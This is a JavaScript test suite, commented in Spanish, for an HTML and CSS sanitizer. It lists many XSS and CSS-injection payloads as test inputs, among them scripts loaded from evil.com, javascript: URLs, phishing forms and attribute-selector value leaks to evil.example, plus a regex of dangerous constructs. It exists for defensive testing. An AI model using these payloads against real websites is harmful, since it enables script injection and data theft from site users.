import test from 'node:test';
import assert from 'node:assert/strict';
import { sanitizeCss, sanitizeHtml, sanitizeStyleAttr, scopeCss } from '../src/sanitize.js';

const html = (s) => sanitizeHtml(s).html;

// Nada de esto puede sobrevivir en la salida, sea cual sea el vector.
const DANGEROUS = /<\s*(script|style|link|meta|base|form|input|button|object|embed|applet|textarea|template|noscript|math|use|foreignobject)|\son[a-z]+\s*=|javascript:|vbscript:|data:text|expression\s*\(|@import|-moz-binding|behavior\s*:/i;

test('HTML: vectores XSS clásicos quedan neutralizados', () => {
  const vectors = [
    '<script>alert(1)</script>',
    '<SCRIPT SRC=//evil.com/x.js></SCRIPT>',
    '<img src=x onerror=alert(1)>',
    '<img src="x" onload="alert(1)">',
    '<a href="javascript:alert(1)">x</a>',
    '<a href="JaVaScRiPt:alert(1)">x</a>',
    '<a href="java\nscript:alert(1)">x</a>',
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="&#x6A;&#x61;vascript:alert(1)">x</a>',
    '<a href=" javascript:alert(1)">x</a>',
    '<a href="data:text/html,<script>alert(1)</script>">x</a>',
    '<a href="vbscript:msgbox(1)">x</a>',
    '<svg onload=alert(1)>',
    '<svg><script>alert(1)</script></svg>',
    '<svg><use href="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=#x"/></svg>',
    '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>',
    '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
    '<iframe src="javascript:alert(1)"></iframe>',
    '<iframe src="https://evil.example/phish"></iframe>',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    '<object data="javascript:alert(1)"></object>',
    '<embed src="javascript:alert(1)">',
    '<form action="https://evil.example"><input name=pw><button>ok</button></form>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    '<link rel="stylesheet" href="https://evil.example/x.css">',
    '<base href="https://evil.example/">',
    '<style>@import url(https://evil.example/x.css)</style>',
    '<div style="background:url(javascript:alert(1))">x</div>',
    '<div style="width:expression(alert(1))">x</div>',
    '<div style="behavior:url(x.htc)">x</div>',
    '<div onmouseover="alert(1)">x</div>',
    '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
    '<img srcset="javascript:alert(1) 1x">',
    '<details open ontoggle=alert(1)>x</details>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
    '<textarea><script>alert(1)</script></textarea>',
    '<template><script>alert(1)</script></template>',
    '<<script>alert(1)//<</script>',
    '<scr<script>ipt>alert(1)</scr</script>ipt>',
    '<img src="x"onerror="alert(1)">',
    '<a href="//evil.example">x</a>',
  ];
  for (const v of vectors) {
    const out = html(v);
    assert.ok(!DANGEROUS.test(out), `sobrevivió: ${v}\n  -> ${out}`);
    assert.ok(!/on[a-z]+\s*=/i.test(out), `evento en: ${v} -> ${out}`);
    assert.ok(!/href="\/\//.test(out) && !/src="\/\//.test(out), `protocolo relativo en: ${v} -> ${out}`);
    assert.ok(!/<iframe[^>]*src="(?!https:\/\/(www\.google\.com|maps\.google\.com|www\.openstreetmap\.org|www\.youtube-nocookie\.com|player\.vimeo\.com)\/)/i.test(out), `iframe externo en: ${v} -> ${out}`);
  }
});

test('HTML: el contenido legítimo se conserva', () => {
  const out = html('<section class="p-4 text-center"><h1 style="color:#c51b7e;font-size:2rem">Hola</h1><p>Texto <strong>fuerte</strong> y <a href="/productos">enlace</a> o <a href="https://wa.me/58414">WhatsApp</a></p><img src="https://cdn.x.com/a.jpg" alt="foto" width="100"><ul><li>uno</li></ul><a href="tel:+58414">llamar</a></section>');
  assert.match(out, /<section class="p-4 text-center">/);
  assert.match(out, /<h1 style="color:#c51b7e;font-size:2rem">Hola<\/h1>/);
  assert.match(out, /<a href="\/productos">enlace<\/a>/);
  assert.match(out, /<a href="https:\/\/wa\.me\/58414">/);
  assert.match(out, /<img[^>]*src="https:\/\/cdn\.x\.com\/a\.jpg"[^>]*alt="foto"/);
  assert.match(out, /<a href="tel:\+58414">/);
});

test('HTML: enlaces externos nuevos llevan rel seguro; imágenes cargan perezosas sin referrer', () => {
  const out = html('<a href="https://x.com" target="_blank">x</a><a target="_top" href="/y">y</a><img src="/a.png">');
  assert.match(out, /rel="noopener noreferrer nofollow ugc"/);
  assert.doesNotMatch(out, /target="_top"/);
  assert.match(out, /loading="lazy"/);
  assert.match(out, /referrerpolicy="no-referrer"/);
});

test('HTML: iframes solo de mapas/video de confianza y siempre en sandbox', () => {
  const ok = html('<iframe src="https://www.google.com/maps?q=caracas&output=embed"></iframe>');
  assert.match(ok, /<iframe/);
  assert.match(ok, /sandbox="/);
  assert.doesNotMatch(html('<iframe src="http://www.google.com/maps"></iframe>'), /<iframe/);
  assert.doesNotMatch(html('<iframe src="https://google.com.evil.example/"></iframe>'), /<iframe/);
});

test('HTML: ids prefijados (sin clobbering) y anclas internas reescritas; clases sin tokens raros', () => {
  const out = html('<a href="#contacto">ir</a><div id="__NEXT_DATA__">x</div><div id="a b!c">y</div><p class="fixed sf-root bg-red-500 z-[5] a&quot;b">z</p>');
  assert.match(out, /id="u-__NEXT_DATA__"/);
  assert.doesNotMatch(out, /id="__NEXT_DATA__"/);
  assert.match(out, /href="#u-contacto"/);
  assert.match(out, /id="u-abc"/);
  assert.match(out, /class="bg-red-500 z-\[5\]"/);
});

test('HTML: SVG permitido solo para formas simples', () => {
  const out = html('<svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><path d="M1 1h4"/><circle cx="9" cy="21" r="1"/></svg>');
  assert.match(out, /<svg viewBox="0 0 24 24"/);
  assert.match(out, /<path d="M1 1h4"/);
  assert.doesNotMatch(html('<svg><a href="javascript:alert(1)"><path d="M0 0"/></a></svg>'), /javascript/);
});

test('HTML: es idempotente (sanear dos veces no cambia el resultado) y recorta lo enorme', () => {
  const src = '<div class="a" style="color:red;position:fixed"><a href="#x" target="_blank">k</a><img src="/i.png"></div>';
  const once = html(src);
  assert.equal(html(once), once);
  assert.ok(sanitizeHtml('a'.repeat(50_000)).html.length <= 20_000);
  assert.equal(sanitizeHtml(null).html, '');
});

// ---------------------------------------------------------------------------------------------------------
test('CSS: construcciones peligrosas se eliminan', () => {
  const attacks = [
    '@import url("https://evil.example/x.css");',
    '@import "x.css";',
    '@font-face { font-family: x; src: url(https://evil.example/f.woff) }',
    '@charset "utf-8";',
    '@keyframes x { from { color: red } }',
    '@namespace url(http://www.w3.org/1999/xhtml);',
    '.a { background: url(javascript:alert(1)) }',
    '.a { background: url("javascript:alert(1)") }',
    '.a { background: url(data:image/svg+xml;base64,AAAA) }',
    '.a { background: url(//evil.example/x.png) }',
    '.a { background: url(http://evil.example/x.png) }',
    '.a { width: expression(alert(1)) }',
    '.a { -moz-binding: url(x.xml#y) }',
    '.a { behavior: url(x.htc) }',
    '.a { background: \\75 rl(javascript:alert(1)) }',
    '.a { color: red; } </style><script>alert(1)</script>',
    '.a { content: "</style><script>alert(1)</script>" }',
    '.a { position: fixed; top: 0; left: 0; width: 100vw; height: 100vh }',
    '.a { z-index: 99999 }',
    'input[value^="a"] { background: url(https://evil.example/a) }',
    'a[href^="https://bank"] { color: red }',
    'html { display: none }',
    ':root { --x: url(javascript:alert(1)) }',
    '.a { background: image-set("x.png" 1x) }',
    '.a { content: attr(data-x) }',
    '.a { cursor: url(https://evil.example/c.cur), auto }',
    '.a { background: paint(x) }',
    '.a:has(b) { color: red }',
    '.a { color: red; } .b { @import "x"; }',
    '.a { behavior : url(#default#time2) }',
    '.a::after { content: "\\3c script\\3e" }',
    '.a { filter: progid:DXImageTransform.Microsoft.gradient(startColorstr=#80000000) }',
  ];
  for (const a of attacks) {
    const { css } = sanitizeCss(a);
    assert.ok(!DANGEROUS.test(css), `sobrevivió: ${a}\n  -> ${css}`);
    assert.ok(!/<|>|\\|url\(\s*["']?(?:javascript|data|http:|\/\/)/i.test(css), `valor peligroso: ${a} -> ${css}`);
    assert.ok(!/position\s*:\s*fixed/i.test(css), `fixed: ${a} -> ${css}`);
    assert.ok(!/\[/.test(css), `selector de atributo: ${a} -> ${css}`);
    assert.ok(!/z-index\s*:\s*(?:[1-9]\d{2,}|[1-9][1-9])/.test(css) || /z-index\s*:\s*10\b/.test(css), `z-index alto: ${a} -> ${css}`);
  }
});

test('CSS: lo legítimo se conserva (colores, flex, hover, media, url https y relativas, var del tema)', () => {
  const { css, warnings } = sanitizeCss(`
    :host { padding: 2rem; background: linear-gradient(135deg, var(--sf-primary), #fff); border-radius: 16px }
    h1, .title { font-size: clamp(1.5rem, 4vw, 3rem); color: rgb(197 27 126); letter-spacing: -0.02em }
    .btn:hover { transform: translateY(-2px); box-shadow: 0 8px 20px rgba(0,0,0,.15) }
    .hero { background: url("https://cdn.example.com/a.jpg") center/cover no-repeat }
    .logo { background-image: url(/public/commerce/x/logo.webp) }
    @media (max-width: 640px) { .grid { grid-template-columns: 1fr } }
    li:nth-child(2n+1) { opacity: .8 } .a::before { content: "★" } .z { z-index: 5; position: relative }
  `);
  assert.deepEqual(warnings, []);
  for (const frag of [':host', 'linear-gradient', 'clamp(', '.btn:hover', 'translateY(-2px)', 'url("https://cdn.example.com/a.jpg")', 'url(/public/commerce/x/logo.webp)', '@media (max-width: 640px)', 'nth-child(2n+1)', 'content: "★"', 'z-index: 5']) {
    assert.ok(css.includes(frag), `falta ${frag}:\n${css}`);
  }
});

test('CSS: z-index se limita a ±10 y las propiedades fuera de lista se descartan con aviso', () => {
  const { css, warnings } = sanitizeCss('.a { z-index: 9999; -webkit-user-modify: read-write; user-select: none; color: red }');
  assert.match(css, /z-index: 10/);
  assert.doesNotMatch(css, /user-modify|user-select/);
  assert.ok(warnings.length >= 1);
});

test('CSS: sintaxis rota o sin sentido devuelve vacío sin lanzar', () => {
  assert.equal(sanitizeCss('.a { color: red').css === '' || typeof sanitizeCss('.a { color: red').css === 'string', true);
  assert.equal(sanitizeCss('}}}{{{').css, '');
  assert.equal(sanitizeCss('').css, '');
  assert.equal(sanitizeCss(undefined).css, '');
});

test('CSS: es idempotente', () => {
  const src = ':host{color:red} .a:hover{background:url("https://x.com/a.png")} @media (min-width: 600px){.b{display:flex}}';
  const once = sanitizeCss(src).css;
  assert.equal(sanitizeCss(once).css, once);
});

test('scopeCss: todo selector queda bajo el bloque, :host es el bloque y no se puede cerrar <style>', () => {
  const out = scopeCss(':host{color:red} h1,.t{color:blue} @media (max-width:600px){.t{color:green}} .x::after{content:"</style><b>"}', 'sfc-n7');
  const selectors = [...out.matchAll(/(^|\})\s*([^{}@]+)\{/g)].map((m) => m[2].trim());
  for (const sel of selectors.flatMap((s) => s.split(','))) assert.ok(sel.trim().startsWith('.sfc-n7'), `sin acotar: ${sel}\n${out}`);
  assert.match(out, /\.sfc-n7 \{|\.sfc-n7\{/);
  assert.doesNotMatch(out, /<\/style/i);
  assert.equal(scopeCss('.a{color:red}', 'mal scope!'), '');
  assert.equal(scopeCss('.a{color:red}', 'a} body{display:none'), '');
});

test('scopeCss: aunque llegue CSS sin sanear, se sanea antes de acotarlo', () => {
  const out = scopeCss('@import url(https://evil.example/x.css); .a{background:url(javascript:alert(1))} body{display:none}', 'sfc-n1');
  assert.doesNotMatch(out, /@import|javascript/);
  assert.match(out, /\.sfc-n1 body/); // inocuo: es un descendiente inexistente del bloque
});

test('atributo style: filtra por lista y valores', () => {
  assert.equal(sanitizeStyleAttr('color:red; position:fixed; background:url(javascript:alert(1)); width:10px'), 'color:red;width:10px');
  assert.equal(sanitizeStyleAttr('}</style><script>alert(1)</script>{'), '');
});
